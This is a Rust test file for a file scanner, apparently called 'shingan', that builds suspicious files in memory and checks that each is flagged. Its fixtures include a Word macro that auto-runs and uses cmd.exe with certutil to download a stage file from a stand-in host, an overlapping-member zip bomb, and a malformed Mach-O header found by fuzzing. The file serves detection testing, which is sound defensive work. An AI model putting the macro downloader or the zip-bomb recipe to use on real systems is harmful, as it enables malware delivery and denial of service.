//! End to end: files of the formats that carry other content, built here
//! and scanned as a file on disk would be.

use shingan::finding::Artifact;
use shingan::scan::{Context, Profile, scan_bytes};
use shingan::testutil::{CfbBuilder, ZipBuilder, vba_compress};
use std::path::Path;

fn scan(profile: Profile, name: &str, data: &[u8]) -> Artifact {
    scan_bytes(&Context::basic(profile), Path::new(name), data, None)
}

fn lines(artifact: &Artifact) -> Vec<String> {
    artifact
        .findings
        .iter()
        .map(|f| format!("{} {} {}", f.severity.as_str(), f.category, f.description))
        .collect()
}

fn has(artifact: &Artifact, start: &str) -> bool {
    lines(artifact).iter().any(|l| l.starts_with(start))
}

const MACRO: &str = "Attribute VB_Name = \"ThisDocument\"\r\n\
    Sub AutoOpen()\r\n\
    Shell \"cmd.exe /c certutil -urlcache -f http://files.example.test/stage.bin\"\r\n\
    End Sub\r\n";

fn vba_project() -> Vec<u8> {
    let mut module = vec![0x01, 0x16, 0x03, 0x00];
    module.extend(std::iter::repeat_n(0x5a, 300));
    module.extend(vba_compress(MACRO.as_bytes()));
    CfbBuilder::default()
        .stream("VBA/ThisDocument", &module)
        .stream(
            "PROJECT",
            b"ID=\"{00000000-0000-0000-0000-000000000000}\"\r\n",
        )
        .build()
}

fn macro_document() -> Vec<u8> {
    ZipBuilder::default()
        .deflated(
            "[Content_Types].xml",
            br#"<Types><Default Extension="bin" ContentType="application/vnd.ms-office.vbaProject"/></Types>"#,
        )
        .deflated("word/document.xml", b"<w:document><w:body/></w:document>")
        .deflated("word/vbaProject.bin", &vba_project())
        .build()
}

#[test]
fn a_macro_document_is_opened_down_to_what_the_macro_does() {
    let artifact = scan(Profile::Default, "invoice.docm", &macro_document());
    assert_eq!(artifact.kind, "ooxml");
    for start in [
        "INFO zip-info Office document (OOXML): 3 members",
        "MED office-macro word/vbaProject.bin: VBA macros: 1 modules, 4 lines (ThisDocument)",
        "HIGH macro-autorun word/vbaProject.bin: macro that runs by itself when the document is opened or closed: autoopen",
        "HIGH macro-exec word/vbaProject.bin: macro starts programs: shell, cmd.exe",
        // The macro's text is compressed twice over in the file; the
        // pattern rules still see it.
        "MED url ",
    ] {
        assert!(
            has(&artifact, start),
            "missing {start:?} in {:#?}",
            lines(&artifact)
        );
    }
    // The file is compressed by design: its entropy is not a finding.
    assert!(!lines(&artifact).iter().any(|l| l.contains("entropy-map")));
}

#[test]
fn the_same_content_under_a_macro_free_name_is_called_out() {
    let artifact = scan(Profile::Default, "invoice.docx", &macro_document());
    assert!(
        has(&artifact, "MED office-macro word/vbaProject.bin:"),
        "{:#?}",
        lines(&artifact)
    );
    assert!(
        lines(&artifact)
            .iter()
            .any(|l| l.contains("office-disguised"))
    );
}

#[test]
fn no_checks_keeps_the_inner_strings_and_drops_the_structure() {
    let mut ctx = Context::basic(Profile::Default);
    ctx.checks = false;
    let artifact = scan_bytes(&ctx, Path::new("invoice.docm"), &macro_document(), None);
    assert!(has(&artifact, "MED url "), "{:#?}", lines(&artifact));
    assert!(!lines(&artifact).iter().any(|l| l.contains("macro")));
}

#[test]
fn an_old_format_document_is_an_ole_file() {
    let mut module = vec![0x01, 0x16, 0x03, 0x00];
    module.extend(vba_compress(MACRO.as_bytes()));
    let doc = CfbBuilder::default()
        .stream("WordDocument", &[0u8; 4200])
        .stream("Macros/VBA/ThisDocument", &module)
        .build();
    let artifact = scan(Profile::Light, "invoice.doc", &doc);
    assert_eq!(artifact.kind, "ole");
    assert!(has(&artifact, "INFO ole-info Word document: 2 streams"));
    assert!(has(
        &artifact,
        "HIGH macro-exec macro starts programs: shell, cmd.exe"
    ));
}

#[test]
fn an_archive_that_declares_little_and_unpacks_to_much_is_stopped() {
    // One member of 16 MiB of zeros, and fifty directory entries for it
    // that each declare one byte: 19 KB on disk. Read by what it declares,
    // it costs fifty times 16 MiB of work against 50 bytes of budget.
    let mut builder = ZipBuilder::default()
        .deflated("z.bin", &vec![0u8; 16 << 20])
        .declaring(1);
    for n in 1..50 {
        builder = builder.again(&format!("z{n:05}.bin"));
    }
    let zip = builder.build();
    assert!(zip.len() < 32 * 1024, "{}", zip.len());
    let artifact = scan(Profile::Default, "probe.zip", &zip);
    for start in [
        "INFO zip-info ZIP archive: 50 members, 50 B unpacked by its own account, 64.0 MB read",
        "MED zip-overlap members that share bytes of the file with another member",
        "MED zip-size members that do not unpack to the size the archive declares for them",
    ] {
        assert!(has(&artifact, start), "missing {start:?} in {artifact:#?}");
    }
    // Four members fill the budget; the other forty-six are left closed.
    assert!(
        artifact
            .skipped
            .iter()
            .any(|s| s.reason.starts_with("46 of 50 members were not opened")),
        "{:#?}",
        artifact.skipped
    );
}

#[test]
fn a_program_whose_numbers_overflow_in_the_parsing_library_still_gets_a_report() {
    // Found by fuzzing. The library that reads Mach-O headers adds the
    // entry offset to an address from the file without checking the sum.
    // A build that checks arithmetic panics there, and the scan contains
    // it; a release build wraps, and the value is one shingan never uses.
    // Either way the file gets its report.
    let mut file = Vec::new();
    let word = |file: &mut Vec<u8>, value: u32| file.extend_from_slice(&value.to_le_bytes());
    let long = |file: &mut Vec<u8>, value: u64| file.extend_from_slice(&value.to_le_bytes());
    // The header: 64-bit, arm64, a program, two load commands.
    for value in [0xfeed_facf, 0x0100_000c, 0, 2, 2, 72 + 24, 0, 0] {
        word(&mut file, value);
    }
    // LC_SEGMENT_64 `__TEXT`, one byte further in memory than in the file.
    word(&mut file, 0x19);
    word(&mut file, 72);
    file.extend_from_slice(b"__TEXT\0\0\0\0\0\0\0\0\0\0");
    for value in [1, 0x4000, 0, 0x4000] {
        long(&mut file, value);
    }
    for value in [5, 5, 0, 0] {
        word(&mut file, value);
    }
    // LC_MAIN, with an entry offset that no file can hold.
    word(&mut file, 0x8000_0028);
    word(&mut file, 24);
    long(&mut file, u64::MAX);
    long(&mut file, 0);
    file.resize(0x4000, 0);

    let artifact = scan(Profile::Default, "tool", &file);
    assert_eq!(artifact.kind, "macho");
    assert!(
        has(&artifact, "INFO macho-info") || !artifact.skipped.is_empty(),
        "{artifact:#?}"
    );
}

#[test]
fn an_archive_of_text_is_clear_at_the_default_threshold() {
    let zip = ZipBuilder::default()
        .deflated("notes/a.txt", b"minutes of the meeting, nothing more")
        .deflated("notes/b.csv", b"name,count\nwidgets,4\n")
        .build();
    let artifact = scan(Profile::Default, "notes.zip", &zip);
    assert_eq!(artifact.kind, "zip");
    assert_eq!(
        lines(&artifact),
        ["INFO zip-info ZIP archive: 2 members, 57 B unpacked"]
    );
}
